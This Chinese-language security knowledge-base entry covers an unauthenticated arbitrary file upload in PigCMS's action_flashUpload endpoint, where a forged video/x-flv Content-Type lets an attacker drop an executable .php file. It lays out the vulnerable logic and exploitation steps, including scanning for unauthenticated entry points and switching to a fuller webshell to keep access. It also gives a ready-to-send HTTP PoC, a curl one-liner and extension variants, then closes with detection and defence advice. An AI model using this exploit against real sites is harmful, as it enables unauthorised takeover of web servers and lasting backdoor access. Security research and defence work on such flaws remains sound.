---
id: web-generic-file-upload-pigcms-flashupload-content-type-filename-php
title: PigCMS action_flashUpload 未授权上传：Content-Type 伪装 flash、后缀取自文件名即可落地 .php
type: scenario
domain: web
path: web/generic/file-upload
technique: pigcms-flashupload-content-type-filename-php
tags:
- php
- file-upload
- cms
- pigcms
- unauthenticated
- content-type
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V869
  verified_at: '2026-11-16T18:28:06+08:00'
  notes: 已对照原文与47张图片核对：action_flashUpload 源码白名单/后缀取文件名末段/MAIN_URL_ROOT 回显路径与 img23-27 一致，本地与目标(PHP 5.5.38)执行 phpinfo 均有截图；已修正未授权入口扫描方式与回显 URL 表述。未在本机复现，目标侧后续被蓝队删马/关站为原环境结果。
url: /docs/web/generic/file-upload/web-generic-file-upload-pigcms-flashupload-content-type-filename-php/
draft: false
kb_aliases:
- PigCMS flash 上传 getshell
- 小猪CMS 前台任意文件上传
- action_flashUpload 未授权上传
- filePath video/x-flv 上传 php
---

## 一句话结论

PigCMS（小猪CMS，ThinkPHP 3.x 架构）后台入口 `admin.php` 下的 `action_flashUpload` 上传接口没有登录校验：类型判断只比对客户端提交的 multipart `Content-Type` 是否属于 flash 白名单，而落盘后缀直接取上传文件名最后一个 `.` 之后的部分。提交 `Content-Type: video/x-flv` 且文件名为 `1.php`，文件就以 `.php` 落到 Web 根内 `upload/images/年/月/日/` 下并被 PHP 解析，未授权 getshell。

## 原理

- 入口为 `POST /<安装目录>/manage/admin.php?m=manage&c=background&a=action_flashUpload`，字段名 `filePath`。该 action 通过源码文件路径字典做未授权可达性扫描时被确认无需会话即可访问（作者先用自己的工具遍历源码目录列出 PHP 文件路径，再在 Intruder 里按响应差异筛选出未授权入口文件）。
- 服务端校验逻辑（伪代码，按原文源码整理）：

```php
$flash = $_FILES['filePath'];
if ($flash['type'] != 'application/x-shockwave-flash'
    && $flash['type'] != 'application/octet-stream'
    && $flash['type'] != 'video/x-flv') {
    echo '您上传的不是flash';
} elseif ($flash['size'] > 5000000) {
    echo '您上传的文件不能超过5M';
} else {
    $suffix = last(explode('.', $flash['name']));   // 后缀取自原始文件名
    move_uploaded_file($flash['tmp_name'],
        $dstFolder.$time.$rand.'.'.$suffix);        // 无后缀白名单
    echo MAIN_URL_ROOT.'/upload/images/'.$year.'/'.$month.'/'.$day.'/'.$time.$rand.'.'.$suffix;
}
```

- 成立原因有两个可控点叠加：multipart part 的 `Content-Type` 与 `filename` 都由客户端随意填写，服务端既没有用 `finfo_file`/`getimagesize` 读取真实内容，也没有把后缀强制改成图片扩展名或重命名；白名单只限制“声明类型”，不限制“真实类型 + 后缀”。
- 上传目录位于 Web 根内（`/cms/upload/images/...`），PHP 可直接解析，响应体回显上传路径（原文测试环境回显 `MAIN_URL_ROOT/upload/images/年/月/日/<time><rand>.<ext>`，该常量未展开），访问即执行。作者在本地复现（PHP 5.4.45）后对目标（Windows Server 2012 + PHP 5.5.38）上传成功并执行了 phpinfo。

## 触发条件

- 目标为包含该 `background` 控制器的 PigCMS 版本，且 `action_flashUpload` 未纳入登录/权限校验（不同版本、不同部署的鉴权覆盖可能不同，需先做未授权可达性确认）。
- 上传目录在 Web 根内且允许解析 PHP。
- 无需后台账号；与站点使用 IIS 还是 Apache 无关（作者目标为 IIS/PHP 5.5.38，本地为 Apache/PHP 5.4.45）。

## 利用步骤

1. 指纹识别 PigCMS：首页/后台静态资源、上传接口 title、`admin.php?m=...&c=...&a=...` 的 ThinkPHP 3.x 路由形态等。
2. 用源码中的文件/控制器路径生成字典，对 `admin.php?m=manage&c=background&a=action_flashUpload` 等 action 批量请求，按响应码/长度差异筛选未授权入口。
3. 构造 multipart 上传：字段名 `filePath`，`filename="1.php"`，该 part 的 `Content-Type` 写 `video/x-flv`（或 `application/octet-stream`、`application/x-shockwave-flash`）。
4. 从响应正文提取回显的上传路径（形如 `/cms/upload/images/2021/10/31/1635691177AbCd.php`），浏览器访问确认执行。
5. 换成功能更全的 webshell 维持访问；注意该入口随时可能被防守方删除或加鉴权。

## PoC

```http
POST /cms/manage/admin.php?m=manage&c=background&a=action_flashUpload HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="filePath"; filename="1.php"
Content-Type: video/x-flv

<?php phpinfo(); ?>
------x--
```

等价 curl：

```bash
curl -s -X POST 'http://target/cms/manage/admin.php?m=manage&c=background&a=action_flashUpload' \
  -F 'filePath=@shell.php;filename=shell.php;type=video/x-flv'
```

原始请求实测约 200 字节，响应为 302 且正文回显 `MAIN_URL_ROOT/upload/images/.../xxxx.php`。

## 变体与关联

- 白名单值可互换：`application/octet-stream`、`application/x-shockwave-flash` 同样放行；文件名任意后缀（`.php`、`.phtml`、`.php5` 等，取决于目标解析配置）。
- 同产品的另一个上传函数 `action_picUpload` 会把上传文件按 MIME 强制改名为 `.jpg`/`.gif`/`.png`，jpg 分支还会走 GD 缩放重编码，不能直接 getshell，审计时应与 `action_flashUpload` 区分。
- 通用技术见 [[web-generic-file-upload-content-type-trust-bypass]]；同文章的未授权数据面出口见 [[web-php-pigcms-database-export-backup-sql-unauth-download]]。
- 边界：若服务端改用 `finfo_file`/`getimagesize` 校验并强制重命名后缀，或上传目录禁止脚本执行，本链失效。

## 检测与防御

- 检测：访问日志中 `action_flashUpload` 请求携带 flash 类 Content-Type 但 filename 为脚本后缀；`upload/images/` 下出现 `.php` 文件；响应体回显的上传路径与请求时间/随机串对应。
- 防御：所有 manage 模块 action 强制登录与权限校验；类型判断改为读取文件真实内容（`finfo_file`）并做扩展名白名单，统一重命名；上传目录移出 Web 根或禁止脚本解析；删除/升级存在该未授权接口的版本。
